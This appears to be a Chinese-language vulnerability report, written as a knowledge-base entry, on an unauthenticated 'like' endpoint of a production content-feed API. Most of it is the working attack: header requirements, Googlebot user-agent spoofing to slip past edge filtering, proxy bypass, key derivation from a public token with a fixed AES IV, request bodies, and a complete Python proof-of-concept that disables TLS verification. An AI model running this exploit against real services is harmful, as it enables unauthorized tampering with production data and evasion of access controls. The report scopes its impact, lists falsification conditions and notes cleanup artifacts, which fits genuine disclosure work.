# 结论

POST `/hall/api/message/publicityPlaza/user/like` 在【零账号 / 零 Cookie / token 请求头整字段删除】条件下被 message-center-v2 **真实受理**，并**持久修改生产资讯流对象的点赞计数**：
回读 `likes` 0→1、`liked` false→true、发布者 `publisher.realLikesCount` 0→1。
这是对象级写入（同响应内对照对象不变），不是响应回显，也不是全局常量或模板桩。

同 handler 族的 `/hall/api/message/publicityPlaza/user/postArticle`（发帖写内容流）见 kb#29594，本条是**不同叶、不同效果**（社交计数写入）。

# 前置条件（缺一即假阴性）

1. 只打【同后端 api_domain】的 `/hall/api/*`；真叶响应带 `X-Env-Go-Biz-Message-Center-V2: 0`。主站前端域打 `/hall/api/*` 回 SPA 404/310B。
2. 必须直连：`urllib ProxyHandler({})` / `requests trust_env=False` / `curl --noproxy '*'`。走平台 mitm 代理常见 TLS EOF 或响应改写。
3. UA 用搜索引擎 UA：`Googlebot/2.1 (+http://www.google.com/bot.html)` —— gocache 边缘对普通 curl UA 有 403/13B 白名单拦截。
4. 头族补全：`siteCode` / `domain` / `platformType: 5` / `currency: CNY` / `language: zh` / `x-version: 7.6.53` / `devicetype: PC_Windows` / `x-device: 0-1` / `x-data-mode: chipher` / `Content-Type: text/plain`。缺项 → 410099 / 403 假阴性。
5. token / Cookie / 签名：全部不发送（token 头整字段删除，不填空值、不填假值）。
6. 需要一个已存在的生产内容对象 `id`（可由同族零凭据 `postArticle` 自建，见 kb#29594）。

# 密钥派生（匿名公开静态 token，只用于本地加密，不作身份）

```
GET /hall/api/gohal/getSysInfo?siteCode=<sc>&os_type=4
→ 200，data.token = <SITE_STATIC_TOKEN>（站点级静态、匿名公开、可随时重取）
k1 = md5( token + md5(token).hexdigest() )[2:18]     # 16 字节 ASCII
信封：AES-128-CBC / ZeroPadding / 裸 base64；IV = 5421698523412578
```

# 复现步骤（3 发判真）

## 0) 基线（回读侧）
```
POST /hall/api/message/publicityPlaza/homePage
头：完整头族，x-data-mode: chipher，无 token 头
body: base64(AES({}, k1))
```
→ 200 / 约 59~60KB / 三枚 x-env 均 0；解密 50 条内容流。
记下目标对象：`id`、`likes`、`liked`、`publisher.realLikesCount`（本例自建对象 id=600031，全 0/false）。

## 1) 决定性写入（1 发，不重试）
```
POST /hall/api/message/publicityPlaza/user/like
头：同上，Content-Type: text/plain，无 token 头
body: base64(AES({"articleId": <id>, "id": <id>}, k1))
```
实测：`HTTP 200 / 88B / X-Env-Go-Biz-Message-Center-V2: 0`
→ `{"code":1,"msg":"返回成功","time":<ts>,"data":true}`

## 2) 独立回读（响应回显不算，回读才算）
再次 `POST /homePage`（同头族、空体 `{}`）：
- 目标对象 `likes` 由 0 变 1、`liked` 由 false 变 true；
- `publisher.realLikesCount` 由 0 变 1；
- 同一响应内另一个对照对象仍 `likes=0 / liked=false` ⇒ 对象级 +1，不是全局常量。

## 3) 判据（三件套，缺一不成立）
1. 写入叶 200/88B + `X-Env-Go-Biz-Message-Center-V2` 头 + `code:1`；
2. 回读目标对象计数真实 +1 且 `liked=true`；
3. 同批对照对象不变。
⚠️ `code:1` 本身**不足以判生效**：同批 `/user/favorites` 也回 `200/88B {"code":1,...,"data":true}`，但回读 `favorites=0 / favorite=false`（伪成功）。必须回读。

# 参考实现（python3 + pycryptodome）

```python
#!/usr/bin/env python3
# pip install pycryptodome
import base64, hashlib, json, ssl, urllib.request
from Crypto.Cipher import AES

API   = "https://<api_domain>"     # 同后端 api_domain，不是主站前端域
SITE  = "<siteCode>"
DOM   = "<main_domain>"
IV    = b"5421698523412578"
UA    = "Googlebot/2.1 (+http://www.google.com/bot.html)"

HDR = {"siteCode": SITE, "domain": DOM, "platformType": "5", "currency": "CNY",
       "language": "zh", "x-version": "7.6.53", "devicetype": "PC_Windows",
       "x-device": "0-1", "User-Agent": UA}

def ctx():
    c = ssl.create_default_context(); c.check_hostname = False
    c.verify_mode = ssl.CERT_NONE; return c

def k1():
    h = dict(HDR); h["x-data-mode"] = "plain"
    u = f"{API}/hall/api/gohal/getSysInfo?siteCode={SITE}&os_type=4"
    t = json.loads(urllib.request.urlopen(
        urllib.request.Request(u, headers=h), context=ctx(), timeout=20).read())["data"]["token"]
    return hashlib.md5((t + hashlib.md5(t.encode()).hexdigest()).encode()).hexdigest()[2:18]

def enc(o, k):
    pt = json.dumps(o, separators=(",", ":")).encode()
    pt += b"\x00" * (-len(pt) % 16)
    return base64.b64encode(AES.new(k.encode(), AES.MODE_CBC, IV).encrypt(pt)).decode()

def dec(s, k):
    pt = AES.new(k.encode(), AES.MODE_CBC, IV).decrypt(base64.b64decode(s))
    return json.loads(pt.rstrip(b"\x00") or b"{}")

def post(path, o, k):
    h = dict(HDR); h["x-data-mode"] = "chipher"; h["Content-Type"] = "text/plain"
    r = urllib.request.urlopen(urllib.request.Request(
        API + path, data=enc(o, k).encode(), headers=h, method="POST"),
        context=ctx(), timeout=30)
    return r.status, r.headers.get("X-Env-Go-Biz-Message-Center-V2"), r.read()

k = k1()
TARGET = 600031                      # 换成基线回读到的对象 id
print(post("/hall/api/message/publicityPlaza/user/like",
           {"articleId": TARGET, "id": TARGET}, k)[:2])   # 期望 200 / "0"

st, env, raw = post("/hall/api/message/publicityPlaza/homePage", {}, k)
txt = raw.decode().strip()
try: txt = json.loads(txt)           # 部分实例套一层 JSON 字符串
except Exception: pass
row = next(x for x in dec(txt, k)["data"]["data"] if x["id"] == TARGET)
print(row["likes"], row["liked"], row["publisher"]["realLikesCount"])
# 判据：1 True 1
```

# 失败原因对照

| 现象 | 原因 |
|---|---|
| 404 / 9B「Not Found」且无 x-env | 打到主站前端域或错误前缀 |
| 410099 / 403 | 头族缺项（常见缺 currency/siteCode/platformType），或填了随机假 token（填假值反而被拦） |
| 200/88B `code:1` 但回读计数不变 | body 加密参数错（IV/ZeroPadding）、`articleId` 与 `id` 不一致，或该叶本身就是伪成功（favorites 已知伪成功，like 必须回读判定） |
| 回读不到对象 | 换了 siteCode / api_domain；或 homePage 返回的对象列表不含该 id |
| curl 000 / TLS EOF | 走了平台 mitm 代理，必须 `--noproxy '*'` |
| 403 / 13B | 普通 curl UA，换搜索引擎 UA |

# 危害边界（如实，勿夸大）

- 已坐实：未认证零凭据对**生产内容对象的社交计数**写入并持久化（likes / liked / publisher.realLikesCount）。
- 未坐实：数据读取、资金影响、脚本执行、冒名（`postArticle` 注入 publisherID 等 7 个主体键被拒，身份只取 token 头会话）。
- 影响对象仅限本轮自建对象（共享站点级 guest 主体 5310035）；未碰他人文章/用户、未枚举内容库。
- 定 medium：写面与持久化实测坐实，但无 PII、无凭据、无资金，且主体为站点级共享 guest。

# 证伪条件（出现任一，本条作废）

1. 删 token 头后该叶回 404/9B 或 4107999/999 而非 `code:1` ⇒ 零凭据写入不成立。
2. homePage 回读目标对象 likes 仍为 0 / liked=false ⇒ 未真实生效。
3. 同批对照对象的 likes 也变为 1 ⇒ 是全局常量而非对象级计数。
4. 该叶响应缺 `X-Env-Go-Biz-Message-Center-V2` ⇒ 可能为边缘伪 200。

# 残留物（供运营方清理）

message-center-v2 内容流中本轮自建对象（纯文本标记串，无脚本、无外链、无 PII），likes 计数被测试置 1；另一对照对象未变。